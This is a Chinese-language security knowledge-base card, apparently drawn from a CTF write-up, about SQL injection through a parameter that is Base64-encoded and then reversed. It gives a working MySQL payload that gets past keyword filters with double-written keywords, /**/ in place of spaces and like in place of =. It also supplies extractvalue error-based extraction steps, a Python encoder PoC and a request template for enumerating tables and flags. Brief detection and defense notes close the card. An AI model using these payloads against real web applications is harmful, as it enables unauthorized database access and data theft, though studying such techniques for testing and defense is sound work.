---
id: web-generic-sqli-reversed-base64-param-double-write-extractvalue
title: 逆序 Base64 参数 SQL 注入（==QM 即 1）：还原编码后靠关键字双写、/**/ 代空格、like 代等号与 extractvalue 报错闭式拖库
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-reversed-base64-param-double-write-extractvalue
tags:
- sqli
- mysql
- base64
- reversed
- double-write
- extractvalue
- error-based
- waf-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1340
  verified_at: '2026-12-17T01:36:56+08:00'
  notes: V1340 已对照原文全文与 27 张截图核对：==QM/==gM/x0iM 对应 1/2/2-1（图14-16）、报错回显（图17）、base64 逆序 payload（图18-19）均与原文一致；extractvalue payload 字符串与原文逐字一致；dedup new 复核成立；原文未给版本号/受影响版本。未实机复现。
url: /docs/web/generic/sqli/web-generic-sqli-reversed-base64-param-double-write-extractvalue/
draft: false
kb_aliases:
- 逆序 Base64 注入
- base64 倒序参数注入
- ==QM 注入
- 双写 extractvalue 报错注入
---

## 一句话结论

当注入点参数是“先 Base64 再把字符串整体逆序”的私有编码（`==QM` 逆序为 `MQ==` 解出 "1"）时，把 payload 按同一变换编码后再发即可把任意注入串送到 SQL 层；关键字 and/select/or 与空格、等号被过滤时，用单次双写（anandd / seleselectct / infoorrmation_schema）、`/**/` 代空格、`like` 代等号，配 `extractvalue(1,concat(0x7e,...))` 报错注入逐条取表名与 flag。

## 原理

- 编码识别：`id===QM` 中参数值 `==QM` 逆序后是 `MQ==`，base64 解出 "1"；`==gM` 逆序 `Mg==` 解出 "2"；`x0iM` 逆序 `Mi0x` 解出 "2-1"。即服务端 `base64_decode(strrev(param))` 后把结果直接拼进 `id=<值>` 的 SQL 表达式（无引号），所以 `2-1` 也被求值并返回 id=1 的行——确认可注入。
- 过滤：fuzz 发现 `and`、`select`、`or`、空格、`=` 等的命中都被替换为空（单次非递归）。绕过：关键字双写（`anandd`→and、`seleselectct`→select、`infoorrmation_schema`→information_schema）；`/**/` 替空格；`like` 替 `=`。
- 回显：页面有 SQL 报错回显，用 `extractvalue(1, concat(0x7e, (子查询)))` 报错注入；每次取一行（`limit 0,1`），把 `group_concat` 换成 `concat(table_name)` 逐步枚举。
- 每个 payload 先经 `reverse(base64encode(payload))` 编码再放进 id 参数。

## 触发条件

- 参数值在服务端经 `base64_decode(strrev(x))`（或等价逆序+base64）解码后拼接进 SQL 表达式。
- 页面有 MySQL 报错回显（否则转盲注）。
- 存在黑名单：对关键字做单次替换为空，且过滤空格与 `=` 等。

## 利用步骤

1. 识别编码：参数值为 `==QM`/`==gM` 这类形如 base64 倒序的串，试 reverse 后 base64 解码；用 `2-1` 的编码 `x0iM` 验证表达式求值。
2. 写编码脚本：`base64.b64encode(s).decode()[::-1]`。
3. 构造报错注入 payload（编码前）：`0/**/anandd/**/extractvalue(1,concat(0x7e,(seleselectct/**/concat(table_name)/**/from/**/infoorrmation_schema.tables/**/where/**/table_schema/**/like/**/database()/**/limit/**/0,1)))#`。
4. 编码后放进 id 参数，按报错内容枚举表名、列名、flag。
5. 记录 payload 与回显。

## PoC

```python
import base64
def enc(s):
    return base64.b64encode(s.encode()).decode()[::-1]

payload = "0/**/anandd/**/extractvalue(1,concat(0x7e,(seleselectct/**/concat(table_name)/**/from/**/infoorrmation_schema.tables/**/where/**/table_schema/**/like/**/database()/**/limit/**/0,1)))#"
print(enc(payload))
```

```text
GET /web/a/index.php?id=<enc(payload)> HTTP/1.1
# 回显：XPATH syntax error: '~<库名>'
```

说明：仅用于授权测试；未对真实站点执行。

## 变体与关联

- 变体：逆序与 base64 的顺序可能互换（`strrev(base64_decode())`），按解码结果验证；可叠加 URL 编码。
- 关联：[[web-generic-sqli-base64-encoded-param-tamper]]（Base64 编码参数注入，本卡多一层“整体逆序”的私有变换）；[[web-generic-sqli-keyword-double-write-bypass]]（双写还原关键字）；[[web-generic-sqli-mysql-error-payload-syntax-mutation]]（报错注入变形）。
- 边界：若过滤是递归多次替换、或 `like` 与 `=` 都被禁，需换用其他比较方式；报错被关时转盲注。

## 检测与防御

- 检测：参数值呈 base64 倒序特征；请求中出现 `/**/`、`anandd`、`seleselectct`、`extractvalue` 等 WAF 特征。
- 防御：参数化查询/预编译；服务端不要对参数做 base64+逆序后直接拼 SQL；WAF 对双写/注释空格等变形做归一化检测。
